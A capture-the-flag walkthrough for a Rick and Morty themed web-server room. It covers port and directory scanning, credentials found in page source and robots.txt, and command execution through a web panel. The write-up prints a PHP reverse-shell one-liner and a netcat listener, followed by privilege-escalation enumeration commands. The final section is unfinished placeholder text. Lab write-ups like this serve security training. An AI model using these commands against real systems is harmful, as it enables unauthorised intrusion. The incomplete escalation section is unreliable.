
![image](https://github.com/user-attachments/assets/7815cd52-9508-4c01-ba31-2841e786d362)
A Rick and Morty CTF. Help turn Rick into a human!

“Quick 30 minute adventure they said. Well better go fast.”

I added the Target IP Address “10.10.16.235” into /etc/hosts as picklerick_thm
![image](https://github.com/user-attachments/assets/e6b5c048-e413-4362-b77b-f3f1907f5bc6)

You want to start by opening your Terminal and running nmap against the server. I used the command in the following style to get as much of relevant information I possibly could: `nmap -sV -A picklerick_thm`
![image](https://github.com/user-attachments/assets/a0800c9e-e90a-49cc-afaa-f9d49bbe63e4)

Based on the information I was able to notice that there's  two relevant ports open. SSH and http port. Let's start by exploring the HTTP port through the webpage.

Visiting the Target IP Address on the browser leads to a page with the following information
![image](https://github.com/user-attachments/assets/a6898bd9-216e-4dd4-88a9-726fe88b4417)

By inspecting the page source we can notice that there’s a username that has been left in as a comment: Setting down R1ckRul3s into my notepad for future reference.

![image](https://github.com/user-attachments/assets/6dfdd59c-6d98-4cdd-a20c-3e94835071f5)

Using gobuster to search for directories I found new accessible addresses, such as the /assets page & robots.txt I used the big.txt from dirb to find these pages. Command was `gobuster dir -w /usr/share/wordlists/dirb/big.txt -u http://picklerick_thm`
![image](https://github.com/user-attachments/assets/ef22b970-2978-4357-a986-b518ecb9a876)



Navigating to http://picklerick_thm/robots.txt enabled me to find this weird word. `Wubbalubbadubdub` Might end up being relevant so added it to my notes.
![image](https://github.com/user-attachments/assets/d0bd2696-e9c0-4232-b94e-6c5eb6cf0652)


Assets index itself enabled me to find some different images, and made me think that there’s a possibility for further enumeration through gobuster. I decided to give it another go via using different directory text files.
![image](https://github.com/user-attachments/assets/ebde2fdd-4296-42ac-a5ec-2e57ed2f0d63)

`gobuster dir -w /usr/share/wordlists/seclists/Discovery/Web-Content/PHP.fuzz.txt -u http://picklerick_thm/` provided me with /login.php address.
![image](https://github.com/user-attachments/assets/6af1a939-5867-4254-862d-9c5d3df54a1e)



I put the /login.php after the ip address of the server and got a login page as an end result.
Remembering that we found the username `R1ckRul3s`, I set it as the username. For password I inserted the `Wubbalubbadubdub` we found from robots.txt
![image](https://github.com/user-attachments/assets/9478060b-8b0b-4934-946a-8b28a2a7b4e2)

I got in and was looking at a command panel
![image](https://github.com/user-attachments/assets/f6552c95-64b3-4eb4-b12e-376c05ad3d16)

Writing ls -la gave a few results. this is clearly the Apache servers directory system. Let’s see what the Sup3rS3cretPickl3Ingred.txt is. 
![image](https://github.com/user-attachments/assets/7b3b8dfe-a321-4532-8867-58edad348139)

Initially I tried to use `cat Sup3rS3cretPickl3Ingred.txt`, which is traditional for reading text files in any linux based systems, however using `cat` is not allowed. Instead by using `less` to read the text file, as an end result I received the first ingredient
![image](https://github.com/user-attachments/assets/9be763eb-37c9-4c70-b022-e7b4e3592e62)
![image](https://github.com/user-attachments/assets/5c546af1-059e-4a1e-9de9-f575381d6729)


Executing `whoami` the portal told me I’m www-data. This meant the execution permissions would have been limited. As we’re clearly browsing the browser structure through a php script, there had to be a way to pull a reverse shell from the webserver to the attacker pc, and then become root by running commands I could not run through the script. Time to do some googling.

There’s [https://www.revshells.com/](https://www.revshells.com/) which I suggest for you to bookmark in your browser for future reference. I chose the PHP proc_open as my thing to paste into the portals execution. Before executing the command in portal I made sure to use netcat as a listener on the port where I want to pull the reverse shell. In this case: `4444` by using the command: `nc -nvlp 4444`

![image](https://github.com/user-attachments/assets/ff004ef1-0d1e-4da0-ae5d-ee4f88a79b6f)

![image](https://github.com/user-attachments/assets/127781eb-c3de-4bdb-abae-fbceba7e69a1)

Executing the command `php -r '$sock=fsockopen("YOUR.IP.ADDRESS.LOCAL",4444);$proc=proc_open("sh", array(0=>$sock, 1=>$sock, 2=>$sock),$pipes);'` enables you to get a reverse shell. 

![image](https://github.com/user-attachments/assets/ba6af7ca-09f2-4d09-8098-f40f8d3ca797)

Now you should be able to see the files on the terminal. But it seems you're not able to go deeper in to the system structure. We need to be able to escalate our privileges to become the root.

7. Privilege Escalation
7.1. Enumeration
Once you have shell access, you can:

Check sudo permissions:
bash
Copy
Edit
sudo -l
Explore binaries with SUID bits:
bash
Copy
Edit
find / -perm -4000 2>/dev/null
Reference [GTFOBins](https://gtfobins.github.io/) for potential privilege escalation paths.
7.2. SSH Exploit (Example)
If you find something interesting with SSH or other binaries, you can search GTFOBins for steps. For instance, if you have certain permissions to run ssh, you might be able to escalate privileges with a known exploit.

(Adapt this section once you identify the actual escalation vector in the challenge.)


Additional Resources
[revshells.com](https://www.revshells.com/) for easily generating reverse shell payloads.
[GTFOBins](https://gtfobins.github.io/) for privilege escalation techniques on various binaries.
HackTricks for comprehensive enumeration and exploitation tips.